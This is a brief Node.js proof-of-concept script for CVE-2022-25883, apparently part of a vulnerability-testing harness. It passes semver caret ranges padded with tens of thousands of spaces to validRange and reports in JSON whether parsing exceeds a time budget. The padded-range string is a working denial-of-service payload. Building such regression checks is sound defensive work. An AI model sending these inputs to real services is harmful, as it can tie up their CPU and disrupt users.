// CVE-2022-25883: whitespace handling in range parsing backtracked super-linearly.
// Triggered = validRange on a caret range padded with spaces blows the time budget.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const semver = require(path.resolve(root, process.env.ATHAR_ENTRY || "index.js"));

const budgetMs = 1500;
let worst = 0;
let at = 0;
let triggered = false;
for (const n of [5000, 20000, 50000, 100000]) {
  const s = "^" + " ".repeat(n) + "1.0.0";
  const t0 = Date.now();
  try { semver.validRange(s); } catch (e) { /* invalid input is fine, time is the signal */ }
  const dt = Date.now() - t0;
  if (dt > worst) { worst = dt; at = n; }
  if (dt > budgetMs) { triggered = true; break; }
}
process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? `validRange took ${worst} ms on ${at} padding spaces (super-linear)`
    : `validRange stayed under ${budgetMs} ms up to 100000 spaces (worst ${worst} ms)`,
  metrics: { worst_ms: worst, spaces: at },
}) + "\n");
